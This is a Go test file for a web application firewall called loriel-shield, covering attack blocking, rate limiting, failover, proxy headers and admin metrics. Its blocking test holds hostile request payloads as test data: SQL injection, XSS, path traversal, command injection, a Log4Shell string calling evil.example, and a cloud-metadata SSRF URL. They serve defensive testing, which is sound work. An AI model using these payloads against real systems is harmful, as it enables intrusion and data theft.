package app

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"log/slog"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/LorieL06/loriel-shield/internal/config"
)

type syncBuffer struct {
	mu  sync.Mutex
	buf bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *syncBuffer) entries(t *testing.T) []map[string]any {
	t.Helper()
	b.mu.Lock()
	defer b.mu.Unlock()
	var out []map[string]any
	for _, line := range strings.Split(strings.TrimSpace(b.buf.String()), "\n") {
		if line == "" {
			continue
		}
		var m map[string]any
		if err := json.Unmarshal([]byte(line), &m); err != nil {
			t.Fatalf("bad log line %q: %v", line, err)
		}
		out = append(out, m)
	}
	return out
}

func (b *syncBuffer) lastRequest(t *testing.T) map[string]any {
	t.Helper()
	entries := b.entries(t)
	for i := len(entries) - 1; i >= 0; i-- {
		if entries[i]["msg"] == "request" {
			return entries[i]
		}
	}
	t.Fatal("no request log entry")
	return nil
}

func backend(t *testing.T, name string) *httptest.Server {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/healthz" {
			_, _ = io.WriteString(w, "ok")
			return
		}
		w.Header().Set("Server", "gunicorn")
		w.Header().Set("X-Backend", name)
		_ = json.NewEncoder(w).Encode(map[string]string{
			"backend": name,
			"xff":     r.Header.Get("X-Forwarded-For"),
			"real_ip": r.Header.Get("X-Real-Ip"),
		})
	}))
	t.Cleanup(srv.Close)
	return srv
}

type harness struct {
	app   *App
	proxy *httptest.Server
	admin *httptest.Server
	logs  *syncBuffer
}

func newHarness(t *testing.T, upstreams []string, mutate func(*config.Config)) *harness {
	t.Helper()
	cfg := config.Default()
	cfg.Upstreams = upstreams
	cfg.RateLimit.RequestsPerSecond = 1000
	cfg.RateLimit.Burst = 1000
	cfg.Rules.Custom = []config.CustomRule{{ID: "CUSTOM-001", Targets: []string{"path"}, Pattern: `^/debug(/|$)`}}
	if mutate != nil {
		mutate(&cfg)
	}
	if err := cfg.Validate(); err != nil {
		t.Fatalf("test config invalid: %v", err)
	}
	logs := &syncBuffer{}
	a, err := New(&cfg, slog.New(slog.NewJSONHandler(logs, nil)), "test")
	if err != nil {
		t.Fatal(err)
	}
	h := &harness{app: a, proxy: httptest.NewServer(a.Handler()), admin: httptest.NewServer(a.AdminHandler()), logs: logs}
	t.Cleanup(h.proxy.Close)
	t.Cleanup(h.admin.Close)
	return h
}

func (h *harness) get(t *testing.T, path string, headers map[string]string) (*http.Response, string) {
	t.Helper()
	req, err := http.NewRequest("GET", h.proxy.URL+path, nil)
	if err != nil {
		t.Fatal(err)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	return send(t, req)
}

func send(t *testing.T, req *http.Request) (*http.Response, string) {
	t.Helper()
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	return resp, string(body)
}

func TestEndToEndAttacksAreBlocked(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, nil)

	tests := []struct {
		name    string
		path    string
		headers map[string]string
		method  string
		ctype   string
		body    string
		rule    string
	}{
		{name: "sqli union", path: "/products?id=1%20UNION%20SELECT%20username,password%20FROM%20users", rule: "SQLI-001"},
		{name: "sqli tautology double encoded", path: "/login?user=admin%2527%2520OR%2520%25271%2527%253D%25271", rule: "SQLI-002"},
		{name: "xss", path: "/search?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", rule: "XSS-001"},
		{name: "traversal double encoded", path: "/static/%252e%252e/%252e%252e/etc/passwd", rule: "TRAV-001"},
		{name: "null byte traversal", path: "/download?file=..%2f..%2fapp%2fconfig.yaml%00.png", rule: "TRAV-001"},
		{name: "command injection", path: "/ping?host=127.0.0.1%3Bwhoami", rule: "CMDI-001"},
		{name: "scanner", path: "/", headers: map[string]string{"User-Agent": "sqlmap/1.8.2#stable (https://sqlmap.org)"}, rule: "SCAN-001"},
		{name: "dotenv", path: "/.env", rule: "FILE-001"},
		{name: "git", path: "/.git/config", rule: "FILE-001"},
		{name: "wp on non wp site", path: "/wp-login.php", rule: "FILE-003"},
		{name: "log4shell header", path: "/", headers: map[string]string{"X-Api-Version": "${jndi:ldap://evil.example/a}"}, rule: "JNDI-001"},
		{name: "ssrf", path: "/fetch?url=http://169.254.169.254/latest/meta-data/iam/", rule: "SSRF-001"},
		{name: "custom rule", path: "/debug/vars", rule: "CUSTOM-001"},
		{name: "json body", path: "/api/login", method: "POST", ctype: "application/json", body: `{"user":"admin' or 1=1 -- ","pass":"x"}`, rule: "SQLI-002"},
		{name: "form body", path: "/comment", method: "POST", ctype: "application/x-www-form-urlencoded", body: "text=%3Cimg+src%3Dx+onerror%3Dalert(1)%3E", rule: "XSS-002"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			method := tt.method
			if method == "" {
				method = "GET"
			}
			req, err := http.NewRequest(method, h.proxy.URL+tt.path, strings.NewReader(tt.body))
			if err != nil {
				t.Fatal(err)
			}
			if tt.ctype != "" {
				req.Header.Set("Content-Type", tt.ctype)
			}
			for k, v := range tt.headers {
				req.Header.Set(k, v)
			}
			resp, _ := send(t, req)
			if resp.StatusCode != http.StatusForbidden {
				t.Fatalf("status %d, want 403", resp.StatusCode)
			}
			entry := h.logs.lastRequest(t)
			if entry["rule_id"] != tt.rule || entry["decision"] != "block" {
				t.Fatalf("log %v, want rule %s", entry, tt.rule)
			}
		})
	}

	resp, body := h.get(t, "/products?id=42&sort=price", nil)
	if resp.StatusCode != 200 || !strings.Contains(body, `"backend":"a"`) {
		t.Fatalf("clean request: %d %s", resp.StatusCode, body)
	}
	if resp.Header.Get("Server") != "" || resp.Header.Get("X-Content-Type-Options") != "nosniff" {
		t.Fatalf("headers %v", resp.Header)
	}
}

func TestDetectMode(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, func(c *config.Config) { c.Mode = config.ModeDetect })
	resp, _ := h.get(t, "/?q=1%20union%20select%201", nil)
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	if entry := h.logs.lastRequest(t); entry["decision"] != "detect" || entry["rule_id"] != "SQLI-001" {
		t.Fatalf("log %v", entry)
	}
}

func TestRoundRobinAndFailover(t *testing.T) {
	a := backend(t, "a")
	b := backend(t, "b")
	h := newHarness(t, []string{a.URL, b.URL}, func(c *config.Config) { c.HealthCheck.FallThreshold = 1 })

	count := map[string]int{}
	for range 6 {
		resp, _ := h.get(t, "/", nil)
		count[resp.Header.Get("X-Backend")]++
	}
	if count["a"] != 3 || count["b"] != 3 {
		t.Fatalf("distribution %v", count)
	}

	b.Close()
	h.app.Checker().CheckAll(context.Background())
	for range 4 {
		resp, _ := h.get(t, "/", nil)
		if resp.Header.Get("X-Backend") != "a" {
			t.Fatalf("traffic went to dead upstream: %v", resp.Header)
		}
	}
	_, metrics := get(t, h.admin.URL+"/metrics")
	bURL, _ := url.Parse(b.URL)
	if !strings.Contains(metrics, fmt.Sprintf(`shield_upstream_up{upstream="%s"} 0`, bURL.Host)) {
		t.Fatalf("upstream gauge not updated:\n%s", metrics)
	}

	a.Close()
	h.app.Checker().CheckAll(context.Background())
	resp, _ := h.get(t, "/", nil)
	if resp.StatusCode != http.StatusServiceUnavailable {
		t.Fatalf("status %d, want 503", resp.StatusCode)
	}
	if code, _ := get(t, h.admin.URL+"/readyz"); code != 503 {
		t.Fatalf("readyz %d", code)
	}
}

func TestRateLimitEndToEnd(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, func(c *config.Config) {
		c.RateLimit.RequestsPerSecond = 0.5
		c.RateLimit.Burst = 3
	})
	var codes []int
	for range 5 {
		resp, _ := h.get(t, "/", nil)
		codes = append(codes, resp.StatusCode)
	}
	want := []int{200, 200, 200, 429, 429}
	for i := range want {
		if codes[i] != want[i] {
			t.Fatalf("codes %v, want %v", codes, want)
		}
	}
	resp, _ := h.get(t, "/", nil)
	if resp.Header.Get("Retry-After") == "" {
		t.Fatal("missing Retry-After")
	}
	_, metrics := get(t, h.admin.URL+"/metrics")
	for _, want := range []string{`shield_requests_total{decision="rate_limited"} 3`, "shield_ratelimit_tracked_clients 1"} {
		if !strings.Contains(metrics, want) {
			t.Fatalf("metrics missing %q:\n%s", want, metrics)
		}
	}
}

func TestSpoofedXFFDoesNotBypassBlockList(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, func(c *config.Config) {
		c.IPBlock = []string{"127.0.0.1"}
	})
	resp, _ := h.get(t, "/", map[string]string{"X-Forwarded-For": "8.8.8.8"})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("status %d", resp.StatusCode)
	}
	if entry := h.logs.lastRequest(t); entry["client_ip"] != "127.0.0.1" || entry["decision"] != "ip_blocked" {
		t.Fatalf("log %v", entry)
	}
}

func TestTrustedProxyChain(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, func(c *config.Config) {
		c.TrustedProxies = []string{"127.0.0.0/8"}
		c.IPBlock = []string{"203.0.113.0/24"}
	})
	resp, body := h.get(t, "/", map[string]string{"X-Forwarded-For": "192.0.2.44"})
	if resp.StatusCode != 200 {
		t.Fatalf("status %d", resp.StatusCode)
	}
	var seen map[string]string
	_ = json.Unmarshal([]byte(body), &seen)
	if seen["real_ip"] != "192.0.2.44" || seen["xff"] != "192.0.2.44, 127.0.0.1" {
		t.Fatalf("upstream saw %v", seen)
	}
	resp, _ = h.get(t, "/", map[string]string{"X-Forwarded-For": "203.0.113.5"})
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("real client behind proxy must be blocked, got %d", resp.StatusCode)
	}
}

func TestPathRuleFromConfig(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, func(c *config.Config) {
		c.PathRules = []config.PathRule{{ID: "admin-private", Prefix: "/admin", Action: "deny", AllowFrom: []string{"10.0.0.0/8"}}}
	})
	resp, _ := h.get(t, "/Admin/../admin/panel", nil)
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("status %d", resp.StatusCode)
	}
	if entry := h.logs.lastRequest(t); entry["rule_id"] != "admin-private" || entry["decision"] != "path_denied" {
		t.Fatalf("log %v", entry)
	}
}

func TestAdminEndpoints(t *testing.T) {
	up := backend(t, "a")
	h := newHarness(t, []string{up.URL}, nil)
	h.get(t, "/?q=%3Cscript%3E", nil)
	h.get(t, "/", nil)

	if code, body := get(t, h.admin.URL+"/healthz"); code != 200 || body != "ok\n" {
		t.Fatalf("healthz %d %q", code, body)
	}
	if code, body := get(t, h.admin.URL+"/readyz"); code != 200 || !strings.Contains(body, `"healthy_upstreams":1`) {
		t.Fatalf("readyz %d %q", code, body)
	}
	code, body := get(t, h.admin.URL+"/rules")
	if code != 200 || !strings.Contains(body, `"id": "SQLI-001"`) || !strings.Contains(body, `"id": "CUSTOM-001"`) {
		t.Fatalf("rules %d %s", code, body)
	}
	_, metrics := get(t, h.admin.URL+"/metrics")
	for _, want := range []string{
		`shield_requests_total{decision="block"} 1`,
		`shield_requests_total{decision="allow"} 1`,
		`shield_rule_matches_total{rule="XSS-001",category="xss"} 1`,
		`shield_upstream_responses_total{upstream=`,
		`shield_request_duration_seconds_count 2`,
		`shield_build_info{version="test",goversion="go`,
		"shield_rules_loaded 22",
	} {
		if !strings.Contains(metrics, want) {
			t.Errorf("metrics missing %q", want)
		}
	}
	if code, _ := get(t, h.admin.URL+"/nope"); code != 404 {
		t.Fatalf("unknown admin path %d", code)
	}
}

func TestNewRejectsBadRuleConfig(t *testing.T) {
	cfg := config.Default()
	cfg.Upstreams = []string{"http://127.0.0.1:1"}
	cfg.Rules.Disabled = []string{"NOT-A-RULE"}
	if _, err := New(&cfg, nil, "test"); err == nil || !strings.Contains(err.Error(), "NOT-A-RULE") {
		t.Fatalf("expected unknown rule error, got %v", err)
	}
}

func TestServeAndGracefulShutdown(t *testing.T) {
	up := backend(t, "a")
	cfg := config.Default()
	cfg.Upstreams = []string{up.URL}
	cfg.Timeouts.Shutdown = config.Duration{Duration: 2 * time.Second}
	cfg.RateLimit.IdleTTL = config.Duration{Duration: time.Second}
	logs := &syncBuffer{}
	a, err := New(&cfg, slog.New(slog.NewJSONHandler(logs, nil)), "test")
	if err != nil {
		t.Fatal(err)
	}
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	adminLn, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	ctx, cancel := context.WithCancel(context.Background())
	done := make(chan error, 1)
	go func() { done <- a.Serve(ctx, ln, adminLn) }()

	code, body := get(t, "http://"+ln.Addr().String()+"/hello")
	if code != 200 || !strings.Contains(body, `"backend":"a"`) {
		t.Fatalf("proxy %d %s", code, body)
	}
	if code, _ := get(t, "http://"+adminLn.Addr().String()+"/healthz"); code != 200 {
		t.Fatalf("admin %d", code)
	}

	cancel()
	select {
	case err := <-done:
		if err != nil {
			t.Fatalf("Serve returned %v", err)
		}
	case <-time.After(5 * time.Second):
		t.Fatal("Serve did not stop")
	}
	if _, err := net.DialTimeout("tcp", ln.Addr().String(), 200*time.Millisecond); err == nil {
		t.Fatal("listener still open after shutdown")
	}
	var started, stopping bool
	for _, e := range logs.entries(t) {
		started = started || e["msg"] == "shield started"
		stopping = stopping || e["msg"] == "shutting down"
	}
	if !started || !stopping {
		t.Fatal("lifecycle logs missing")
	}
}

func TestRunFailsOnBusyPort(t *testing.T) {
	busy, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer busy.Close()
	cfg := config.Default()
	cfg.Upstreams = []string{"http://127.0.0.1:1"}
	cfg.Listen = busy.Addr().String()
	a, err := New(&cfg, nil, "test")
	if err != nil {
		t.Fatal(err)
	}
	if err := a.Run(context.Background()); err == nil {
		t.Fatal("expected bind error")
	}
}

func get(t *testing.T, rawURL string) (int, string) {
	t.Helper()
	resp, err := http.Get(rawURL)
	if err != nil {
		t.Fatal(err)
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, string(body)
}
